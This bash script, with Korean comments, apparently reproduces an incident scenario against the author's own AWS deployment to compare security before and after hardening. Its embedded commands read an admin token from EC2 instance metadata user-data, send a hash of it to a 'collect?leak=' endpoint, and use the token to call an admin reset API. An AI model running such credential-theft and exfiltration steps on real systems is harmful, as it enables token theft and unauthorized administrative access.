#!/usr/bin/env bash
# S4: 앱 서버에 침입한 프로세스가 (1) user_data에서 관리자 토큰을 읽고 (2) 밖으로 보내는 상황을 재현한다.
# 실제 공격 도구는 쓰지 않는다. 외부 목적지는 "내 ALB"(본인 자원)이고 토큰 값은 화면·로그에 남기지 않는다(앞 4자+길이만).
# 사용: scripts/s4-incident.sh <라벨: before|after>
set -euo pipefail
cd "$(dirname "$0")/.."
LABEL=${1:-run}
OUT=tmp/s4-$LABEL; mkdir -p "$OUT"
ALB=$(terraform -chdir=terraform output -raw alb_url | sed 's#http://##')
ASG=$(terraform -chdir=terraform output -raw asg_name)
IID=${IID:-$(aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names "$ASG" \
  --query 'AutoScalingGroups[0].Instances[?LifecycleState==`InService`].InstanceId | [0]' --output text)}
echo "instance=$IID start=$(date +%s) ($(date '+%H:%M:%S'))" | tee "$OUT/meta.txt"

read -r -d '' CMD <<EOF || true
T=\$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')
UD=\$(curl -s -H "X-aws-ec2-metadata-token: \$T" http://169.254.169.254/latest/user-data)
TOK=\$(echo "\$UD" | sed -n "s/^ADMIN_TOKEN='\(.*\)'\$/\1/p" | head -1)
if [ -n "\$TOK" ]; then echo "[1] user_data에서 토큰 발견: \${TOK:0:4}**** (길이 \${#TOK})"; else echo "[1] user_data에 토큰 없음"; fi
echo "[2] 외부(내 ALB):80으로 전송 시도"
CODE=\$(curl -s -m 5 -o /dev/null -w '%{http_code}' "http://$ALB/collect?leak=\$(echo -n "\$TOK" | sha256sum | cut -c1-12)" || true)
echo "    결과 HTTP=\$CODE (000이면 연결 실패/차단)"
echo "[3] 훔친 토큰으로 관리자 API 호출"
if [ -n "\$TOK" ]; then
  CODE=\$(curl -s -m 5 -o /dev/null -w '%{http_code}' -X POST "http://$ALB/admin/reset" -H "x-admin-token: \$TOK" -H 'content-type: application/json' -d '{"seats":300}' || true)
  echo "    결과 HTTP=\$CODE"
else echo "    토큰이 없어 시도 불가"; fi
EOF
scripts/ssm.sh "$IID" "$CMD" | tee "$OUT/attack.txt"
echo "end=$(date +%s)" >> "$OUT/meta.txt"
